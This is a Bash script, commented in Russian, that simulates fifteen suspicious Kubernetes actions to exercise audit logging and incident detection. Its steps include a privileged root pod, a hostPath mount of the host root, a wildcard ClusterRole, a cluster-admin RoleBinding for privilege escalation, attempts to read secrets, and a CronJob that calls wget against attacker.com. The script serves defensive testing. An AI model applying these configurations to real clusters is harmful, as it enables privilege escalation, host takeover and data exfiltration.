#!/bin/bash

# ============================================================
# СКРИПТ СИМУЛЯЦИИ ИНЦИДЕНТОВ БЕЗОПАСНОСТИ
# ============================================================
# Симулирует различные подозрительные действия в Kubernetes
# для тестирования системы аудита и обнаружения инцидентов
# ============================================================

set -e

echo "================================================================"
echo "СИМУЛЯЦИЯ ИНЦИДЕНТОВ БЕЗОПАСНОСТИ В KUBERNETES"
echo "================================================================"
echo ""
echo "⚠️  ВНИМАНИЕ: Этот скрипт выполняет потенциально опасные действия"
echo "    Используйте только в тестовой среде!"
echo ""
echo "Нажмите Enter для продолжения или Ctrl+C для отмены..."
read

# Цвета для вывода
RED='\033[0;31m'
YELLOW='\033[1;33m'
GREEN='\033[0;32m'
NC='\033[0m' # No Color

echo ""
echo -e "${YELLOW}=== Создание namespace для тестирования ===${NC}"
kubectl create namespace secure-ops --dry-run=client -o yaml | kubectl apply -f -
kubectl config set-context --current --namespace=secure-ops

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 1: Создание ServiceAccount с подозрительным именем ===${NC}"
kubectl create serviceaccount monitoring --dry-run=client -o yaml | kubectl apply -f -
echo "✓ ServiceAccount 'monitoring' создан в secure-ops"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 2: Попытка доступа к secrets от нового ServiceAccount ===${NC}"
kubectl auth can-i get secrets --as=system:serviceaccount:secure-ops:monitoring
echo "✓ Проверен доступ к secrets"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 3: Попытка чтения token secret из kube-system ===${NC}"
# Пытаемся получить secret из kube-system (должно быть заблокировано)
kubectl get secrets -n kube-system --as=system:serviceaccount:secure-ops:monitoring 2>&1 || echo "✓ Доступ заблокирован (ожидаемо)"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 4: Создание attacker pod ===${NC}"
kubectl run attacker-pod --image=alpine --command -- sleep 3600 --dry-run=client -o yaml | kubectl apply -f -
echo "✓ Под 'attacker-pod' создан"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 5: Создание ПРИВИЛЕГИРОВАННОГО пода ===${NC}"
cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: privileged-pod
  namespace: secure-ops
spec:
  containers:
  - name: pwn
    image: alpine
    command: ["sleep", "3600"]
    securityContext:
      privileged: true
      runAsUser: 0
  restartPolicy: Never
EOF
echo "✓ Привилегированный под создан (КРИТИЧНО!)"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 6: Kubectl exec в чужой под (kube-system) ===${NC}"
# Пытаемся выполнить команду в поде kube-system
COREDNS_POD=$(kubectl get pods -n kube-system -l k8s-app=kube-dns -o jsonpath='{.items[0].metadata.name}' 2>/dev/null || echo "")
if [ -n "$COREDNS_POD" ]; then
    kubectl exec -n kube-system $COREDNS_POD -- cat /etc/resolv.conf 2>&1 || echo "✓ Exec в coredns выполнен/заблокирован"
else
    echo "✓ CoreDNS под не найден (используем альтернативный сценарий)"
fi

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 7: Попытка удаления audit-policy ===${NC}"
# Пытаемся удалить audit policy (должно быть заблокировано)
kubectl delete configmap audit-policy -n kube-system --as=attacker 2>&1 || echo "✓ Попытка удаления audit-policy зафиксирована"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 8: Создание ClusterRole с избыточными правами ===${NC}"
cat <<EOF | kubectl apply -f -
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: suspicious-cluster-role
rules:
- apiGroups: [""]
  resources: ["secrets"]
  verbs: ["get", "list", "watch", "create", "update", "delete"]
- apiGroups: ["*"]
  resources: ["*"]
  verbs: ["*"]
EOF
echo "✓ ClusterRole с wildcard правами создан (КРИТИЧНО!)"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 9: Создание RoleBinding для эскалации привилегий ===${NC}"
cat <<EOF | kubectl apply -f -
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: escalate-binding
  namespace: secure-ops
subjects:
- kind: ServiceAccount
  name: monitoring
  namespace: secure-ops
roleRef:
  kind: ClusterRole
  name: cluster-admin
  apiGroup: rbac.authorization.k8s.io
EOF
echo "✓ RoleBinding с cluster-admin создан (ЭСКАЛАЦИЯ ПРИВИЛЕГИЙ!)"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 10: Попытка доступа к secrets finance namespace ===${NC}"
# Пытаемся получить secrets из finance namespace
kubectl get secrets -n finance --as=system:serviceaccount:secure-ops:monitoring 2>&1 || echo "✓ Попытка доступа к finance secrets зафиксирована"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 11: Создание пода с hostPath ===${NC}"
cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: hostpath-pod
  namespace: secure-ops
spec:
  containers:
  - name: hostpath
    image: alpine
    command: ["sleep", "3600"]
    volumeMounts:
    - name: host-root
      mountPath: /host
  volumes:
  - name: host-root
    hostPath:
      path: /
      type: Directory
  restartPolicy: Never
EOF
echo "✓ Под с hostPath (доступ к хосту) создан (КРИТИЧНО!)"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 12: Попытка создания пода в kube-system ===${NC}"
kubectl run suspicious-pod -n kube-system --image=alpine --command -- sleep 3600 2>&1 || echo "✓ Попытка создания пода в kube-system зафиксирована"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 13: Попытка изменения Network Policy ===${NC}"
cat <<EOF | kubectl apply -f -
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: malicious-network-policy
  namespace: secure-ops
spec:
  podSelector: {}
  policyTypes:
  - Egress
  egress:
  - to:
    - ipBlock:
        cidr: 0.0.0.0/0  # Разрешаем весь трафик наружу
EOF
echo "✓ Подозрительная Network Policy создана"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 14: Множественные попытки доступа к secrets ===${NC}"
for i in {1..5}; do
    kubectl get secrets --all-namespaces --as=system:serviceaccount:secure-ops:monitoring 2>&1 > /dev/null || true
    sleep 0.5
done
echo "✓ Множественные попытки доступа к secrets выполнены (5 раз)"

echo ""
echo -e "${RED}=== ИНЦИДЕНТ 15: Создание CronJob с подозрительной командой ===${NC}"
cat <<EOF | kubectl apply -f -
apiVersion: batch/v1
kind: CronJob
metadata:
  name: suspicious-cronjob
  namespace: secure-ops
spec:
  schedule: "*/5 * * * *"
  jobTemplate:
    spec:
      template:
        spec:
          containers:
          - name: exfiltrate
            image: alpine
            command: ["/bin/sh", "-c", "wget -O - http://attacker.com/data"]
          restartPolicy: Never
EOF
echo "✓ Подозрительный CronJob создан"

echo ""
echo "================================================================"
echo -e "${GREEN}СИМУЛЯЦИЯ ЗАВЕРШЕНА${NC}"
echo "================================================================"
echo ""
echo "Выполнено 15 подозрительных действий:"
echo "  1. ✓ Создание ServiceAccount"
echo "  2. ✓ Попытка доступа к secrets"
echo "  3. ✓ Попытка чтения kube-system secrets"
echo "  4. ✓ Создание attacker pod"
echo "  5. ✓ Создание привилегированного пода (КРИТИЧНО)"
echo "  6. ✓ kubectl exec в чужой под"
echo "  7. ✓ Попытка удаления audit-policy"
echo "  8. ✓ Создание ClusterRole с wildcard (КРИТИЧНО)"
echo "  9. ✓ Эскалация привилегий через RoleBinding (КРИТИЧНО)"
echo " 10. ✓ Попытка доступа к finance secrets"
echo " 11. ✓ Создание пода с hostPath (КРИТИЧНО)"
echo " 12. ✓ Попытка создания пода в kube-system"
echo " 13. ✓ Изменение Network Policy"
echo " 14. ✓ Множественные попытки доступа к secrets"
echo " 15. ✓ Создание подозрительного CronJob"
echo ""
echo "Все действия записаны в Kubernetes Audit Log"
echo ""
echo "Следующие шаги:"
echo "  1. Получите audit.log из Minikube:"
echo "     minikube cp /tmp/k8s-audit/audit.log ./audit.log"
echo ""
echo "  2. Проанализируйте лог с помощью скрипта:"
echo "     ./analyze-audit.sh audit.log"
echo ""
echo "  3. Изучите отчёт analysis.md"
echo ""
echo -e "${YELLOW}Для очистки тестового namespace:${NC}"
echo "  kubectl delete namespace secure-ops"
echo ""
